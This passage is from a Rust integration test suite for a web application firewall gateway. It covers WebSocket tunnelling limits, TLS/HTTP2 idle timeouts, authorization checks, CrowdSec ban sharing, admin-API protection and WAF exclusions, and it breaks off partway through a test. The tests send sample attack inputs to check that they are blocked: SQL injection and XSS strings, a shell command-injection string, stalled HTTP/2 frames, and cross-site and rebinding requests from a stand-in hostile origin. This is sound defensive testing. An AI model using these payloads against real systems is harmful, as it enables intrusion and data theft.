    let (status, _) = ws_handshake(gw.addr, "/api/stream", "198.51.100.32").await;
    assert!(status.contains("426"), "{status}");
}

/// A tunnel is idle by nature: with no bytes waiting for the client, the write timeout
/// (`limits.write_timeout_secs`) never runs, however long the quiet spell.
#[tokio::test]
async fn websocket_tunnels_stay_open_past_the_write_timeout_while_idle() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let up = start_ws_upstream().await;
    let extra = "[websocket]\nenabled = true\n[limits]\nwrite_timeout_secs = 1\n";
    let gw = start_gateway_for(up, extra).await;
    let (status, mut s) = ws_handshake(gw.addr, "/ws", "198.51.100.33").await;
    assert!(status.contains("101"), "{status}");
    tokio::time::sleep(Duration::from_millis(2500)).await;
    s.write_all(b"still here").await.unwrap();
    let mut buf = [0u8; 64];
    let n = tokio::time::timeout(Duration::from_secs(5), s.read(&mut buf))
        .await
        .unwrap()
        .unwrap();
    assert_eq!(&buf[..n], b"still here");
    let cut = gw
        .state
        .runtime
        .metrics
        .rejected_write_timeout
        .load(std::sync::atomic::Ordering::Relaxed);
    assert_eq!(cut, 0);
}

#[tokio::test]
async fn websocket_is_off_by_default_and_capped() {
    let up = start_ws_upstream().await;
    let gw = start_gateway_for(up, "").await;
    let (status, _) = ws_handshake(gw.addr, "/ws", "198.51.100.40").await;
    assert!(
        status.contains("426"),
        "not passed through by default: {status}"
    );
    let gw = start_gateway_for(up, "[websocket]\nenabled = true\nmax_tunnels = 1\n").await;
    let (first, _keep) = ws_handshake(gw.addr, "/ws", "198.51.100.41").await;
    assert!(first.contains("101"), "{first}");
    let (second, _) = ws_handshake(gw.addr, "/ws", "198.51.100.42").await;
    assert!(second.contains("503"), "max_tunnels: {second}");
}

/// hyper ends a connection's task when it hands the connection over to a tunnel, and the
/// task held the connection's slot of `limits.max_connections_per_ip`: with a cap of 2,
/// two open tunnels left the address's count at 0, and a third connection and a third
/// tunnel were let in (so one address could hold `max_tunnels`). A tunnel now holds the
/// slot for its whole life: tunnels and connections from one address share the cap, and
/// a page's tunnels and its requests fit in it together as before.
#[tokio::test]
async fn websocket_tunnels_hold_their_connection_slot() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let up = start_ws_upstream().await;
    // no trusted proxy: the per-IP cap applies to this test's own 127.0.0.1
    let gw = start_gateway_toml(&format!(
        "upstream = \"http://{up}\"\nmode = \"detect\"\n[websocket]\nenabled = true\n\
         [limits]\nmax_connections_per_ip = 3\n"
    ))
    .await;
    let me: std::net::IpAddr = "127.0.0.1".parse().unwrap();
    let held = || {
        let conns = gw.state.runtime.conns.lock().unwrap();
        conns.get(&me).copied().unwrap_or(0)
    };
    // a page: two tunnels and a keep-alive connection for its requests, within the cap
    let mut tunnels = Vec::new();
    for _ in 0..2 {
        let (status, s) = ws_handshake(gw.addr, "/ws", "198.51.100.60").await;
        assert!(status.contains("101"), "{status}");
        tunnels.push(s);
    }
    let mut page = tokio::net::TcpStream::connect(gw.addr).await.unwrap();
    for _ in 0..2 {
        page.write_all(b"GET /app HTTP/1.1\r\nHost: shop.example\r\n\r\n")
            .await
            .unwrap();
        assert_eq!(raw_status(&mut page).await, 426, "the app's own answer");
    }
    for s in &mut tunnels {
        s.write_all(b"hi").await.unwrap();
        let mut b = [0u8; 2];
        s.read_exact(&mut b).await.unwrap();
        assert_eq!(&b, b"hi");
    }
    assert_eq!(held(), 3, "two tunnels and the page's connection");
    // the cap is full: one more connection and one more tunnel are closed unanswered
    let mut extra = tokio::net::TcpStream::connect(gw.addr).await.unwrap();
    let _ = extra
        .write_all(b"GET /app HTTP/1.1\r\nHost: shop.example\r\n\r\n")
        .await;
    let mut b = [0u8; 64];
    let got = tokio::time::timeout(Duration::from_secs(5), extra.read(&mut b))
        .await
        .expect("closed, not left waiting");
    assert!(
        matches!(got, Ok(0) | Err(_)),
        "one more connection: {:?}",
        got.map(|n| String::from_utf8_lossy(&b[..n]).into_owned())
    );
    let (status, _) = ws_handshake(gw.addr, "/ws", "198.51.100.60").await;
    assert_eq!(status, "", "one more tunnel");
    let rejected = &gw.state.runtime.metrics.connections_rejected;
    assert_eq!(rejected.load(Ordering::Relaxed), 2);
    // a tunnel that closes gives its slot back
    drop(tunnels.pop());
    wait_for("the closed tunnel's slot", || held() == 2).await;
    let (status, _keep) = ws_handshake(gw.addr, "/ws", "198.51.100.60").await;
    assert!(status.contains("101"), "{status}");
}

#[tokio::test]
async fn waf_paranoia_2_blocks_the_strict_patterns() {
    let path = "/p?x=%24a%281%29"; // `$a(1)`: a PHP variable function call
    let default = start_gateway("mode = \"prevent\"").await;
    let r = send(
        default.addr,
        "GET",
        path,
        &[("x-forwarded-for", "198.51.100.50")],
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::OK, "logged only at paranoia 1");
    let strict = start_gateway("mode = \"prevent\"\n[waf]\nparanoia = 2").await;
    let r = send(
        strict.addr,
        "GET",
        path,
        &[("x-forwarded-for", "198.51.100.50")],
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
}

// ---- [tls] ----

const TLS_DIR: &str = concat!(env!("CARGO_MANIFEST_DIR"), "/tests/testdata/tls");

/// A TLS connection to the gateway for `localhost`, offering `alpn`.
async fn tls_connect(
    addr: SocketAddr,
    alpn: &[&[u8]],
) -> tokio_rustls::client::TlsStream<tokio::net::TcpStream> {
    use rustls_pki_types::CertificateDer;
    use rustls_pki_types::pem::PemObject;
    let mut roots = rustls::RootCertStore::empty();
    for c in CertificateDer::pem_file_iter(format!("{TLS_DIR}/ca.pem")).unwrap() {
        roots.add(c.unwrap()).unwrap();
    }
    let provider = Arc::new(rustls::crypto::ring::default_provider());
    let mut cfg = rustls::ClientConfig::builder_with_provider(provider)
        .with_safe_default_protocol_versions()
        .unwrap()
        .with_root_certificates(roots)
        .with_no_client_auth();
    cfg.alpn_protocols = alpn.iter().map(|p| p.to_vec()).collect();
    let tcp = tokio::net::TcpStream::connect(addr).await.unwrap();
    let name = rustls_pki_types::ServerName::try_from("localhost").unwrap();
    tokio_rustls::TlsConnector::from(Arc::new(cfg))
        .connect(name, tcp)
        .await
        .unwrap()
}

#[tokio::test]
async fn tls_with_http2_and_ja4_fingerprints() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let log = std::env::temp_dir().join(format!("pg-tls-{}.jsonl", std::process::id()));
    let _ = std::fs::remove_file(&log);
    let gw = start_gateway(&format!(
        "[tls]\nenabled = true\ncert = \"{TLS_DIR}/cert.pem\"\nkey = \"{TLS_DIR}/key.pem\"\n\
         [log]\ndecisions = \"{}\"\ninclude_allowed = true\n",
        log.display()
    ))
    .await;
    // HTTP/1.1 over TLS
    let mut s = tls_connect(gw.addr, &[b"http/1.1"]).await;
    s.write_all(b"GET /hello HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n")
        .await
        .unwrap();
    let mut out = String::new();
    s.read_to_string(&mut out).await.unwrap();
    assert!(out.starts_with("HTTP/1.1 200"), "{out}");
    assert!(out.contains("upstream GET /hello"), "{out}");
    // HTTP/2 over TLS (ALPN h2)
    let s = tls_connect(gw.addr, &[b"h2", b"http/1.1"]).await;
    assert_eq!(s.get_ref().1.alpn_protocol(), Some(&b"h2"[..]));
    let (mut send_req, conn) =
        hyper::client::conn::http2::handshake(TokioExecutor::new(), TokioIo::new(s))
            .await
            .unwrap();
    tokio::spawn(conn);
    let req = Request::builder()
        .uri("https://localhost/h2-path")
        .body(Full::new(Bytes::new()))
        .unwrap();
    let resp = send_req.send_request(req).await.unwrap();
    assert_eq!(resp.status(), StatusCode::OK);
    assert_eq!(resp.version(), hyper::Version::HTTP_2);
    let body = resp.into_body().collect().await.unwrap().to_bytes();
    assert!(String::from_utf8_lossy(&body).contains("/h2-path"));
    // the JA4 of each connection is logged: TLS 1.3, SNI, ALPN h1 then h2
    tokio::time::sleep(Duration::from_millis(300)).await;
    let lines = std::fs::read_to_string(&log).unwrap_or_default();
    let ja4: Vec<String> = lines
        .lines()
        .filter_map(|l| serde_json::from_str::<serde_json::Value>(l).ok())
        .filter_map(|v| v["tls"]["ja4"].as_str().map(str::to_string))
        .collect();
    assert_eq!(ja4.len(), 2, "{lines}");
    assert!(
        ja4[0].starts_with("t13d") && ja4[0][8..10] == *"h1",
        "{ja4:?}"
    );
    assert!(
        ja4[1].starts_with("t13d") && ja4[1][8..10] == *"h2",
        "{ja4:?}"
    );
    assert_eq!(ja4[0].len(), 36, "{ja4:?}");
    // plain HTTP on the TLS listener: no answer, the connection is closed
    let mut plain = tokio::net::TcpStream::connect(gw.addr).await.unwrap();
    plain
        .write_all(b"GET / HTTP/1.1\r\nHost: localhost\r\n\r\n")
        .await
        .unwrap();
    let mut buf = Vec::new();
    let _ = tokio::time::timeout(Duration::from_secs(2), plain.read_to_end(&mut buf)).await;
    assert!(!String::from_utf8_lossy(&buf).contains("200"), "{buf:?}");
    let _ = std::fs::remove_file(&log);
}

/// What a raw HTTP/2 client sends: the preface, an empty SETTINGS frame, and a HEADERS
/// frame on stream 1 without END_HEADERS (`:method GET`, `:scheme http`), never continued.
const H2_PREFACE: &[u8] = b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n";
const H2_SETTINGS: &[u8] = &[0, 0, 0, 4, 0, 0, 0, 0, 0];
const H2_PARTIAL_HEADERS: &[u8] = &[0, 0, 2, 1, 0, 0, 0, 0, 1, 0x82, 0x86];

/// The types of the HTTP/2 frames in what the gateway sent (6: PING).
fn h2_frame_types(mut bytes: &[u8]) -> Vec<u8> {
    let mut types = Vec::new();
    while bytes.len() >= 9 {
        let len =
            (usize::from(bytes[0]) << 16) | (usize::from(bytes[1]) << 8) | usize::from(bytes[2]);
        types.push(bytes[3]);
        bytes = bytes.get(9 + len..).unwrap_or(&[]);
    }
    types
}

/// hyper's protocol detection after the TLS handshake has no timeout, and its HTTP/2
/// connections had none: with `header_read_timeout_secs = 1`, a client that sent nothing
/// after the handshake (ALPN h2 or http/1.1), half the HTTP/2 preface, the preface and
/// nothing more, or a HEADERS frame it never finished, still had its connection 4 s later
/// (until it closed it itself). Now the start of the connection must come within the
/// header timeout, and an HTTP/2 connection without a new request for that long is
/// pinged, and closed when the answer doesn't come within `write_timeout_secs`. A live
/// client answers the pings: its idle connection stays. HTTP/1.1 and WebSocket tunnels
/// over TLS still work.
#[tokio::test]
async fn tls_connections_that_never_start_a_request_are_closed_live_http2_ones_kept() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let tls = format!(
        "[tls]\nenabled = true\ncert = \"{TLS_DIR}/cert.pem\"\nkey = \"{TLS_DIR}/key.pem\"\n\
         [limits]\nheader_read_timeout_secs = 1\nwrite_timeout_secs = 1\n"
    );
    let gw = start_gateway(&tls).await;
    // a live HTTP/2 client: idle for longer than a ping and its answer take
    let s = tls_connect(gw.addr, &[b"h2"]).await;
    let (mut live, conn) =
        hyper::client::conn::http2::handshake(TokioExecutor::new(), TokioIo::new(s))
            .await
            .unwrap();
    tokio::spawn(conn);
    // raw clients that answer nothing: (what, ALPN, bytes sent, closed after a PING)
    let raw: [(&str, &[u8], Vec<u8>, bool); 5] = [
        ("h2, nothing after the handshake", b"h2", vec![], false),
        (
            "http/1.1, nothing after the handshake",
            b"http/1.1",
            vec![],
            false,
        ),
        (
            "half the HTTP/2 preface",
            b"h2",
            H2_PREFACE[..10].to_vec(),
            false,
        ),
        (
            "the preface and SETTINGS, then nothing",
            b"h2",
            [H2_PREFACE, H2_SETTINGS].concat(),
            true,
        ),
        (
            "a HEADERS frame never finished",
            b"h2",
            [H2_PREFACE, H2_SETTINGS, H2_PARTIAL_HEADERS].concat(),
            true,
        ),
    ];
    let mut runs = Vec::new();
    for (what, alpn, bytes, pinged) in raw {
        let addr = gw.addr;
        runs.push(tokio::spawn(async move {
            let mut s = tls_connect(addr, &[alpn]).await;
            s.write_all(&bytes).await.unwrap();
            s.flush().await.unwrap();
            let t = std::time::Instant::now();
            let mut got = Vec::new();
            let mut buf = [0u8; 1024];
            let closed = loop {
                match tokio::time::timeout(Duration::from_secs(4), s.read(&mut buf)).await {
                    Ok(Ok(0)) | Ok(Err(_)) => break true,
                    Ok(Ok(n)) => got.extend_from_slice(&buf[..n]),
                    Err(_) => break false,
                }
            };
            (what, pinged, closed, t.elapsed(), got)
        }));
    }
    for run in runs {
        let (what, pinged, closed, after, got) = run.await.unwrap();
        assert!(closed, "{what}: still open after {after:?}");
        if pinged {
            let types = h2_frame_types(&got);
            assert!(types.contains(&6), "{what}: a PING first: {types:?}");
            assert!(after >= Duration::from_millis(1500), "{what}: {after:?}");
        } else {
            assert!(got.is_empty(), "{what}: closed unanswered: {got:?}");
        }
    }
    // half a preface, and the two HTTP/2 connections that never finished a request; the
    // silent ones are not counted
    let m = &gw.state.runtime.metrics;
    assert_eq!(m.rejected_header_timeout.load(Ordering::Relaxed), 3);
    // the live client answered the pings: its connection is still there
    tokio::time::sleep(Duration::from_secs(1)).await;
    let req = Request::builder()
        .uri("https://localhost/after-a-quiet-spell")
        .body(Full::new(Bytes::new()))
        .unwrap();
    let resp = live.send_request(req).await.unwrap();
    assert_eq!(resp.status(), StatusCode::OK);
    assert_eq!(resp.version(), hyper::Version::HTTP_2);
    // HTTP/1.1 over TLS: still parsed, and a request its parser refuses is counted
    let mut s = tls_connect(gw.addr, &[b"http/1.1"]).await;
    s.write_all(b"GET /a<b HTTP/1.1\r\nHost: localhost\r\n\r\n")
        .await
        .unwrap();
    let mut out = Vec::new();
    let _ = tokio::time::timeout(Duration::from_secs(2), s.read_to_end(&mut out)).await;
    let out = String::from_utf8_lossy(&out);
    assert!(out.starts_with("HTTP/1.1 400"), "{out}");
    wait_for("the parser's refusal", || {
        m.rejected_bad_request.load(Ordering::Relaxed) == 1
    })
    .await;
    // and a WebSocket over TLS is tunnelled
    let ws = start_gateway_for(
        start_ws_upstream().await,
        &format!("{tls}[websocket]\nenabled = true\n"),
    )
    .await;
    let mut s = tls_connect(ws.addr, &[b"http/1.1"]).await;
    s.write_all(
        b"GET /ws HTTP/1.1\r\nHost: localhost\r\nConnection: Upgrade\r\nUpgrade: websocket\r\n\
          Sec-WebSocket-Version: 13\r\nSec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n\r\n",
    )
    .await
    .unwrap();
    let mut head = Vec::new();
    let mut b = [0u8; 1];
    while !head.ends_with(b"\r\n\r\n") {
        assert_eq!(s.read(&mut b).await.unwrap(), 1, "closed before the head");
        head.push(b[0]);
    }
    assert!(head.starts_with(b"HTTP/1.1 101"), "{head:?}");
    s.write_all(b"over TLS").await.unwrap();
    let mut echo = [0u8; 8];
    s.read_exact(&mut echo).await.unwrap();
    assert_eq!(&echo, b"over TLS");
}

// ---- [authz] ----

/// An upstream that counts the requests it gets.
async fn start_counting_upstream(seen: Arc<std::sync::atomic::AtomicUsize>) -> SocketAddr {
    let l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = l.local_addr().unwrap();
    tokio::spawn(async move {
        loop {
            let (s, _) = l.accept().await.unwrap();
            let seen = seen.clone();
            tokio::spawn(async move {
                let svc = service_fn(move |_req: Request<hyper::body::Incoming>| {
                    seen.fetch_add(1, Ordering::Relaxed);
                    async { Ok::<_, Infallible>(Response::new(Full::new(Bytes::from("app")))) }
                });
                let _ = http1::Builder::new()
                    .serve_connection(TokioIo::new(s), svc)
                    .await;
            });
        }
    });
    addr
}

#[tokio::test]
async fn authz_answers_nginx_and_envoy_checks_without_forwarding() {
    let seen = Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let up = start_counting_upstream(seen.clone()).await;
    for (extra, attack_status) in [
        (
            "[authz]\nenabled = true\npath_prefix = \"/ext_authz\"\n",
            StatusCode::FORBIDDEN,
        ),
        (
            "mode = \"detect\"\n[authz]\nenabled = true\npath_prefix = \"/ext_authz\"\n",
            StatusCode::OK,
        ),
    ] {
        let gw = start_gateway_for(up, extra).await;
        let l = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let authz = l.local_addr().unwrap();
        tokio::spawn(pattern_guard_gateway::serve_authz(gw.state.clone(), l));
        const SQLI: &str = "/search?q=1%27%20UNION%20SELECT%20password%20FROM%20users--";
        // nginx auth_request: the original in X-Original-URI / X-Original-Method
        let nginx = |uri: &'static str, ip: &'static str| async move {
            send(
                authz,
                "GET",
                "/authz",
                &[
                    ("x-original-uri", uri),
                    ("x-original-method", "GET"),
                    ("x-forwarded-for", ip),
                ],
                "",
            )
            .await
        };
        let r = nginx(SQLI, "198.51.100.60").await;
        assert_eq!(r.status, attack_status, "{extra}");
        let r = nginx("/products?id=3", "198.51.100.61").await;
        assert_eq!(r.status, StatusCode::OK);
        assert!(r.headers.contains_key("x-pattern-guard-request-id"));
        assert_eq!(r.headers["x-pattern-guard-action"], "allow");
        // Envoy ext_authz: the original path after the prefix, its own method
        let r = send(
            authz,
            "POST",
            "/ext_authz/search?q=%3Cscript%3Ealert(1)%3C/script%3E",
            &[("x-forwarded-for", "198.51.100.62")],
            "",
        )
        .await;
        assert_eq!(r.status, attack_status);
        // a malformed check
        let r = send(authz, "GET", "/authz", &[("x-original-uri", "no path")], "").await;
        assert_eq!(r.status, StatusCode::BAD_REQUEST);
    }
    assert_eq!(
        seen.load(Ordering::Relaxed),
        0,
        "nothing reaches the application"
    );
}

// ---- [crowdsec] push ----

/// A fake CrowdSec Local API: the decision stream (empty), machine logins (each gets a
/// new token) and alerts, of which the first is refused as unauthorised (an expired
/// token). Returns its address and what it was sent: (path, body) pairs.
async fn start_fake_lapi() -> (SocketAddr, Arc<std::sync::Mutex<Vec<(String, String)>>>) {
    let seen: Arc<std::sync::Mutex<Vec<(String, String)>>> = Arc::default();
    let l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = l.local_addr().unwrap();
    let s2 = seen.clone();
    tokio::spawn(async move {
        loop {
            let (s, _) = l.accept().await.unwrap();
            let seen = s2.clone();
            tokio::spawn(async move {
                let svc = service_fn(move |req: Request<hyper::body::Incoming>| {
                    let seen = seen.clone();
                    async move {
                        let path = req.uri().path().to_string();
                        let auth = req
                            .headers()
                            .get("authorization")
                            .map(|v| v.to_str().unwrap().to_string());
                        let body = req.into_body().collect().await.unwrap().to_bytes();
                        let body = String::from_utf8_lossy(&body).into_owned();
                        let mut g = seen.lock().unwrap();
                        let logins = g.iter().filter(|(p, _)| p == "/v1/watchers/login").count();
                        let (status, answer) = match path.as_str() {
                            "/v1/decisions/stream" => {
                                (200, r#"{"new":[],"deleted":[]}"#.to_string())
                            }
                            "/v1/watchers/login" => (
                                200,
                                format!(r#"{{"code":200,"expire":"x","token":"t{}"}}"#, logins + 1),
                            ),
                            // the first token is refused: the gateway logs in again
                            "/v1/alerts" if auth.as_deref() == Some("Bearer t1") => {
                                (401, String::new())
                            }
                            "/v1/alerts" => (201, r#"["1"]"#.to_string()),
                            _ => (404, String::new()),
                        };
                        if path != "/v1/decisions/stream" {
                            g.push((path, body));
                        }
                        drop(g);
                        let mut r = Response::new(Full::new(Bytes::from(answer)));
                        *r.status_mut() = StatusCode::from_u16(status).unwrap();
                        Ok::<_, Infallible>(r)
                    }
                });
                let _ = http1::Builder::new()
                    .serve_connection(TokioIo::new(s), svc)
                    .await;
            });
        }
    });
    (addr, seen)
}

#[tokio::test]
async fn crowdsec_push_shares_bans_but_not_in_detect_mode() {
    let up = start_upstream().await;
    let (lapi, seen) = start_fake_lapi().await;
    let cs = |mode: &str| {
        format!(
            "mode = \"{mode}\"\n[traps]\npaths = [\"/wp-login.php\"]\n[crowdsec]\nenabled = true\nurl = \"http://{lapi}\"\napi_key = \"k\"\npoll_secs = 1\npush = true\nmachine_id = \"pg-test\"\npassword = \"secret\"\n"
        )
    };
    let detect = start_gateway_for(up, &cs("detect")).await;
    let prevent = start_gateway_for(up, &cs("prevent")).await;
    let trap = |gw: SocketAddr, ip: &'static str| async move {
        send(gw, "GET", "/wp-login.php", &[("x-forwarded-for", ip)], "").await
    };
    trap(detect.addr, "198.51.100.70").await; // recorded, not enforced, not pushed
    assert_eq!(
        trap(prevent.addr, "198.51.100.71").await.status,
        StatusCode::FORBIDDEN
    );
    let pushed = |seen: &std::sync::Mutex<Vec<(String, String)>>| {
        seen.lock()
            .unwrap()
            .iter()
            .filter(|(p, _)| p == "/v1/alerts")
            .map(|(_, b)| b.clone())
            .collect::<Vec<_>>()
    };
    let mut waited = 0;
    while pushed(&seen).len() < 2 && waited < 100 {
        tokio::time::sleep(Duration::from_millis(100)).await;
        waited += 1;
    }
    // refused once (expired token), then pushed after a second login
    let alerts = pushed(&seen);
    assert_eq!(alerts.len(), 2, "{alerts:?}");
    let parse = |b: &str| serde_json::from_str::<serde_json::Value>(b).unwrap()[0].clone();
    let (refused, a) = (parse(&alerts[0]), parse(&alerts[1]));
    assert_eq!(
        refused["source"], a["source"],
        "the refused ban is pushed again"
    );
    assert_eq!(refused["start_at"], a["start_at"], "with the time it began");
    let a = &a;
    assert_eq!(a["scenario"], "pattern-guard/ban");
    assert_eq!(a["source"]["value"], "198.51.100.71");
    let d = &a["decisions"][0];
    assert_eq!(
        (d["type"].as_str(), d["scope"].as_str()),
        (Some("ban"), Some("Ip"))
    );
    assert_eq!(d["value"], "198.51.100.71");
    assert!(d["duration"].as_str().unwrap().ends_with('s'));
    let logins: Vec<String> = (seen.lock().unwrap().iter())
        .filter(|(p, _)| p == "/v1/watchers/login")
        .map(|(_, b)| b.clone())
        .collect();
    assert_eq!(logins.len(), 2, "logged in again after the refusal");
    assert!(logins[0].contains("\"machine_id\":\"pg-test\"") && logins[0].contains("secret"));
    // the detect-mode gateway pushed nothing (it had as many rounds)
    tokio::time::sleep(Duration::from_millis(1200)).await;
    assert!(
        pushed(&seen).iter().all(|b| !b.contains("198.51.100.70")),
        "detect mode must not push"
    );
    let m = send(prevent.admin, "GET", "/metrics", &[], "").await.body;
    assert!(
        m.contains("pattern_guard_crowdsec_bans_pushed_total 1"),
        "{m}"
    );
    assert!(m.contains("pattern_guard_crowdsec_push_failures_total 1"));
}

// ---- [admin] ----

#[tokio::test]
async fn admin_token_browser_checks_events_and_ui() {
    const TOKEN: &str = "admin-token-0123456789abcdef";
    let up = start_upstream().await;
    let gw = start_gateway_for(up, &format!("[admin]\ntoken = \"{TOKEN}\"\n")).await;
    let bearer = format!("Bearer {TOKEN}");
    let auth = [("authorization", bearer.as_str())];
    // a block, for /events
    let attack = "/search?q=1%27%20UNION%20SELECT%20password%20FROM%20users--";
    let r = send(
        gw.addr,
        "GET",
        attack,
        &[("x-forwarded-for", "198.51.100.80")],
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    send(
        gw.addr,
        "GET",
        "/products",
        &[("x-forwarded-for", "198.51.100.81")],
        "",
    )
    .await;

    // open: health and the UI's files (no data in them)
    assert_eq!(
        send(gw.admin, "GET", "/healthz", &[], "").await.status,
        StatusCode::OK
    );
    let ui = send(gw.admin, "GET", "/ui/", &[], "").await;
    assert_eq!(ui.status, StatusCode::OK);
    assert!(ui.body.contains("/ui/app.js") && ui.body.contains("/ui/app.css"));
    let csp = ui.headers["content-security-policy"].to_str().unwrap();
    assert!(
        csp.contains("default-src 'none'") && csp.contains("frame-ancestors 'none'"),
        "{csp}"
    );
    assert_eq!(ui.headers["cache-control"], "no-store");
    let js = send(gw.admin, "GET", "/ui/app.js", &[], "").await;
    assert!(
        js.headers["content-type"]
            .to_str()
            .unwrap()
            .starts_with("text/javascript")
    );
    assert!(js.body.len() > 10_000, "the built UI");
    let css = send(gw.admin, "GET", "/ui/app.css", &[], "").await;
    assert_eq!(css.status, StatusCode::OK);
    let s: serde_json::Value = serde_json::from_str(
        &send(gw.admin, "GET", "/analytics?range=1h", &auth, "")
            .await
            .body,
    )
    .unwrap();
    assert_eq!(s["totals"]["requests"], 2, "the block and the allow: {s}");
    assert_eq!(s["totals"]["actions"]["block"], 1);
    assert_eq!(s["layers"]["waf"], 1);
    assert_eq!(s["top"]["ip"].as_array().unwrap().len(), 2);
    let bad = send(gw.admin, "GET", "/analytics?range=1y", &auth, "").await;
    assert_eq!(bad.status, StatusCode::BAD_REQUEST);
    let root = send(gw.admin, "GET", "/", &[], "").await;
    assert_eq!(
        (root.status, root.headers["location"].to_str().unwrap()),
        (StatusCode::SEE_OTHER, "/ui/")
    );

    // everything else needs the token
    for path in [
        "/analytics",
        "/bans",
        "/metrics",
        "/summary",
        "/events",
        "/inventory",
        "/inventory/openapi.json",
    ] {
        let r = send(gw.admin, "GET", path, &[], "").await;
        assert_eq!(r.status, StatusCode::UNAUTHORIZED, "{path}");
        assert!(r.headers.contains_key("www-authenticate"));
        let wrong = send(
            gw.admin,
            "GET",
            path,
            &[("authorization", "Bearer admin-token-wrong-000000000")],
            "",
        )
        .await;
        assert_eq!(wrong.status, StatusCode::UNAUTHORIZED, "{path}");
        assert_eq!(
            send(gw.admin, "GET", path, &auth, "").await.status,
            StatusCode::OK,
            "{path}"
        );
    }
    let unban = send(gw.admin, "POST", "/bans/unban?ip=192.0.2.1", &[], "").await;
    assert_eq!(unban.status, StatusCode::UNAUTHORIZED);

    // /events: the block, newest first, as its decision-log line; the allow isn't there
    let ev: serde_json::Value = serde_json::from_str(
        &send(gw.admin, "GET", "/events?limit=10", &auth, "")
            .await
            .body,
    )
    .unwrap();
    let events = ev["events"].as_array().unwrap();
    assert_eq!(events.len(), 1, "{ev}");
    assert_eq!(events[0]["pattern_guard"]["action"], "block");
    assert_eq!(events[0]["pattern_guard"]["layer"], "waf");
    assert_eq!(events[0]["src_ip"], "198.51.100.80");
    let s: serde_json::Value =
        serde_json::from_str(&send(gw.admin, "GET", "/summary", &auth, "").await.body).unwrap();
    assert_eq!(
        (s["mode"].as_str(), s["admin_token"].as_bool()),
        (Some("prevent"), Some(true))
    );
    assert!(s["features"]["waf"].as_bool().unwrap());

    // a browser on another site can't use the token-less parts or lift a ban (CSRF), and a
    // name rebound to this address isn't accepted (DNS rebinding)
    let host = gw.admin.to_string();
    let cross = [
        ("sec-fetch-site", "cross-site"),
        ("origin", "https://evil.example"),
    ];
    let r = send(
        gw.admin,
        "POST",
        "/bans/unban?ip=192.0.2.1",
        &[&auth[..], &cross[..]].concat(),
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    let rebound = [("host", "evil.example"), ("sec-fetch-site", "same-origin")];
    assert_eq!(
        send(gw.admin, "GET", "/ui/", &rebound, "").await.status,
        StatusCode::FORBIDDEN
    );
    let own_origin = format!("http://{host}");
    let same = [
        ("sec-fetch-site", "same-origin"),
        ("origin", own_origin.as_str()),
    ];
    let r = send(
        gw.admin,
        "POST",
        "/bans/unban?ip=192.0.2.1",
        &[&auth[..], &same[..]].concat(),
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::OK, "the UI itself: {}", r.body);

    // metrics_public: Prometheus without the token
    let gw2 = start_gateway_for(
        up,
        &format!("[admin]\ntoken = \"{TOKEN}\"\nmetrics_public = true\n"),
    )
    .await;
    assert_eq!(
        send(gw2.admin, "GET", "/metrics", &[], "").await.status,
        StatusCode::OK
    );
    assert_eq!(
        send(gw2.admin, "GET", "/bans", &[], "").await.status,
        StatusCode::UNAUTHORIZED
    );
}

// ---- [[waf.exclusions]] ----

#[tokio::test]
async fn waf_exclusions_let_an_editor_post_html_but_nothing_else() {
    let up = start_upstream().await;
    let dir = std::env::temp_dir().join(format!("pg_gw_excl_{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let log = dir.join("decisions.log");
    let _ = std::fs::remove_file(&log);
    let gw = start_gateway_for(
        up,
        &format!(
            "[waf]\nexclusion_packages = [\"wordpress\"]\n[[waf.exclusions]]\nname = \"snippets\"\npaths = [\"/api/*/snippets\"]\nlocations = [\"json.code\"]\nclasses = [\"command_injection\"]\n[log]\ndecisions = {log:?}\ninclude_allowed = true\n"
        ),
    )
    .await;
    let form = |ip: &'static str| {
        [
            ("content-type", "application/x-www-form-urlencoded"),
            ("x-forwarded-for", ip),
        ]
    };
    let json = |ip: &'static str| {
        [
            ("content-type", "application/json"),
            ("x-forwarded-for", ip),
        ]
    };
    let html = "content=%3Cp%3EHello%3C%2Fp%3E%3Cscript%3Ealert(1)%3C%2Fscript%3E";
    let sqli = format!("{html}&post_title=1%27%20UNION%20SELECT%20user_pass%20FROM%20wp_users--");
    // one client per request, so each request has its own log line
    send(
        gw.addr,
        "POST",
        "/blog/wp-admin/post.php",
        &form("198.51.100.90"),
        html,
    )
    .await;
    send(gw.addr, "POST", "/contact", &form("198.51.100.91"), html).await;
    send(
        gw.addr,
        "POST",
        "/blog/wp-admin/post.php",
        &form("198.51.100.92"),
        &sqli,
    )
    .await;
    send(
        gw.addr,
        "POST",
        "/wp-admin/post.php/../../contact",
        &form("198.51.100.93"),
        html,
    )
    .await;
    send(
        gw.addr,
        "POST",
        "/api/v1/snippets",
        &json("198.51.100.94"),
        r#"{"code":"ls -la | grep conf; id; whoami"}"#,
    )
    .await;
    send(
        gw.addr,
        "POST",
        "/api/v1/snippets",
        &json("198.51.100.95"),
        r#"{"code":"1' UNION SELECT password FROM users--"}"#,
    )
    .await;
    let lines = log_lines(&log, 6).await;
    let of = |ip: &str| {
        let l = lines
            .iter()
            .find(|l| l["src_ip"] == ip)
            .unwrap_or_else(|| panic!("no line for {ip}"));
        let pg = &l["pattern_guard"];
        let waf: Vec<String> = (pg["waf"].as_array().unwrap().iter())
            .map(|f| {
                format!(
                    "{} at {}",
                    f["class"].as_str().unwrap(),
                    f["location"].as_str().unwrap()
                )
            })
            .collect();
        (
            pg["layer"].as_str().unwrap().to_string(),
            waf,
            pg["reasons"].to_string(),
        )
    };
    // the editor's HTML: no WAF finding on the editor's path (WordPress in a subdirectory)
